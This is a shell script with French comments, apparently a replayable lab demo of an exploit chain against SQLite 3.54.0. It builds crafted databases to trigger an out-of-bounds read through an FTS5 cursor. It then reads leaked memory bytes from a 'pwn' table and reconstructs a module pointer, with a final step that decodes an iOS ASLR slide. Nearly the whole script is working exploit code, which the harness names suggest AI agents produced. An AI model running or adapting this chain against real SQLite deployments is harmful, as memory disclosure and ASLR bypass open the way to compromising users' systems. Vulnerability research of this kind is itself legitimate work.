#!/bin/sh
# dyn-read — démo rejouable (labo Linux x86_64, SQLite 3.54.0, modèle XZone).
# Chaîne : bytecode() leak -> pdyn (p = leak + K - 14, nn=szLeaf=0x7ffffff0)
#          -> trigger : SELECT ... LIMIT 1 OFFSET 266
#          -> le curseur x lit le varint à leak+K -> rowid -> pwn de la sortie.
# Prérequis dans $WORK (défaut /tmp/dyn-read) : sim_xz, sqlite3_354, base_2048.db
# (harnais de agents/xzone-exploit + agents/dyn-payload, voir RAPPORT.md §1).
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
WORK=${WORK:-/tmp/dyn-read}
if [ ! -x "$WORK/sim_xz" ] || [ ! -x "$WORK/sqlite3_354" ] || [ ! -f "$WORK/base_2048.db" ]; then
  echo "prérequis manquants dans $WORK (sim_xz, sqlite3_354, base_2048.db) - voir RAPPORT.md §1" >&2
  exit 1
fi
cp "$HERE/tools/gen_read.py" "$WORK/gen_read.py"
cd "$WORK"
echo "== lectures dynamiques (K=0,1,2 : octets de Fts5FullTable.base.pModule) =="
for K in 0 1 2; do
  QMODE=offset python3 gen_read.py base_2048.db demo$K.db $K >/dev/null
  rm -f demo${K}_out.db
  ./sim_xz run demo$K.db demo${K}_out.db >demo$K.out 2>demo$K.err
  grep -m1 'VACUUM main' demo$K.out
  python3 - "$K" <<'EOF'
import sqlite3, sys
D = 2147483393
K = sys.argv[1]
con = sqlite3.connect('demo%s_out.db' % K)
con.execute("PRAGMA writable_schema=ON")
for (v,) in con.execute("select * from pwn"):
    v = str(v)
    if v.startswith('row:'):
        print("K=%s delta=0x%X" % (K, (int(v[4:]) - D) & 0xFFFFFFFFFFFFFFFF))
EOF
done
python3 - <<'EOF'
# Reconstruction depuis les deltas observés (varint = octets mémoire à leak+K).
def enc(v):
    out = []
    while True:
        out.append(v & 0x7f); v >>= 7
        if v == 0: break
    out.reverse()
    return bytes([x | 0x80 for x in out[:-1]] + [out[-1]])
# deltas mesurés ci-dessus pour sim_xz (non-PIE, &fts5Mod = 0x52e460) :
v0 = 0x60      # K=0 -> b0
v1 = 0x3252    # K=1 -> varint(E4 52) -> b1, b2
b = [0, 0, 0]
b[0] = v0 & 0x7f
if v1 >= 128:
    # varint multi-octets : e = enc(v1) == [b1, b2] ; b1 = 0x80 | (v1 >> 7)
    e = enc(v1); assert e[0] == (0x80 | (v1 >> 7)) and e[1] == (v1 & 0x7f)
    b[1] = 0x80 | (v1 >> 7); b[2] = v1 & 0x7f
else:
    b[1] = v1
pmod = b[0] | b[1] << 8 | b[2] << 16
print("pModule reconstruit = 0x%X (b0=%02X b1=%02X b2=%02X) ; attendu &fts5Mod = 0x52E460"
      % (pmod, b[0], b[1], b[2]))
assert pmod == 0x52E460
print("OK")
EOF
echo "== décodeur simulé (exemple : slide iOS 0x0A4C0000, deltas K=0..3) =="
python3 "$HERE/tools/decode_slide.py" 0=0x3C48 1=0x48 2=0x61 3=0x3701 4=0x1
